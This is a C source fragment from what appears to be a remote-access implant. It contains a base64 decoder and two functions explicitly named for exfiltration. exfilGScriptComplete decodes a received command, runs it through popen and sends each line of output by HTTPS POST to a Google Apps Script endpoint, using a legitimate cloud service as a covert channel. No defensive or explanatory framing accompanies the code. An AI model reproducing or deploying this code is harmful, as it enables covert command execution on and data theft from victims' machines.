int lookup(const char target){
    const char *TABLE = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    // printf("Looking up %c\n", target);
    if(target == '='){
        return 0;
    }

    char *ptr = strchr(TABLE, target);
    if(ptr != NULL){
        size_t index = ptr - TABLE;
        return index;
    }
    
    return -1; // Not found
}

char * base64decode(char * input){
    size_t length = strlen(input);
    char * decoded_text = malloc(length);
    char * encoded_text;
    
    // snprintf(decoded, sizeof(decoded), "%s", input);

    
    int current = 0;
    int position_decoded_text = 0;

    // Check whether input includes equal
    if(length%4!=0){
        if(length%4==3){
            length += 2;
            encoded_text = malloc(length);
            snprintf(encoded_text, length, "%s%s", input, "=");
        }else if(length%4==2){
            length += 3;
            encoded_text = malloc(length);
            snprintf(encoded_text, length, "%s%s", input, "==");
        }
    }else{
        length += 1;
        encoded_text = malloc(length);
        snprintf(encoded_text, length, "%s", input);
    }
    // printf("%s %c\n", encoded_text, encoded_text[current+3]);
    while((current+3)< length){
        uint32_t chunk = 
            ((uint32_t)(unsigned char) lookup(encoded_text[current])<< 18) |   
            ((uint32_t)(unsigned char) lookup(encoded_text[current+1])<< 12) | 
            ((uint32_t)(unsigned char) lookup(encoded_text[current+2])<< 6) | 
            ((uint32_t)(unsigned char) lookup(encoded_text[current+3]));
        // basically chunk now contains 24 bits (4*6 bits)
 
        // printf("%032b\n", chunk); 
        decoded_text[position_decoded_text++] = (char) (chunk>>16 & 0b11111111); // Shift chunk to the right and get the left most 6 bits
        decoded_text[position_decoded_text++] = (char) (chunk>>8 & 0b11111111);
        decoded_text[position_decoded_text++] = (char) (chunk & 0b11111111);

        current+=4; // go to the next 4 bytes    
    }

    decoded_text[position_decoded_text] = '\0';
    free(encoded_text);
    return decoded_text;
}

void exfilGScriptHelper(char *message, char *scriptToken){
    char *hostname = "script.google.com";
    char *portNumber = "443";
    char path[255] = {0};
    snprintf(path, sizeof(path), "macros/s/%s/dev", scriptToken);

    char *encoded = url_encode(message);
    char parameter[30000] = {0}; 
    snprintf(parameter, sizeof(parameter), "data=%s", encoded);

    // free(encoded); // TODO: Stop all memory leaks from encoded

    POST_HTTPS(hostname, portNumber, path, parameter);
}

void exfilGScriptComplete(char *command, char *scriptToken){
    FILE *fp;
    char buffer[30000] = {0};  

    char *base64decoded_command = base64decode(command);
    fp = popen(base64decoded_command, "r");

    if (fp == NULL) {
        perror("popen failed");
        exit(EXIT_FAILURE);
    }
    free(base64decoded_command);

    // Case if the command output is too large
    while(fgets(buffer, sizeof(buffer), fp) != NULL) {
        // Remove newline character if present
        size_t len = strlen(buffer);
        if (len > 0 && buffer[len - 1] == '\n') {
            buffer[len - 1] = '\0';
        }
        exfilGScriptHelper(buffer, scriptToken);
    }

    fclose(fp);
}